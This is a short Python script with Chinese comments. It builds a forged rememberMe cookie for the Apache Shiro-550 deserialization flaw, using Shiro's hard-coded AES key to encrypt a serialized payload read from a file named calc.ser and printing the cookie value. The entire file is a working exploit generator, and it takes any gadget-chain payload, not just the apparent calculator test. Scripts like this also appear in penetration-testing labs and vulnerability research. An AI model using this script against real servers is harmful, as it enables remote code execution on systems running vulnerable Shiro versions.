import base64
from Crypto.Cipher import AES
import uuid

# Shiro550 硬编码密钥
key = base64.b64decode("kPH+bIxk5D2deZiIxcaaaA==")

def aes_encrypt(data):
    BS = AES.block_size
    pad = lambda s: s + ((BS - len(s) % BS) * chr(BS - len(s) % BS)).encode()
    iv = uuid.uuid4().bytes  # 随机IV
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(pad(data))
    return base64.b64encode(iv + encrypted).decode()

# 读取序列化文件
with open("calc.ser", "rb") as f:
    payload = f.read()

# 生成 rememberMe 值
cookie_value = aes_encrypt(payload)
print("rememberMe=" + cookie_value)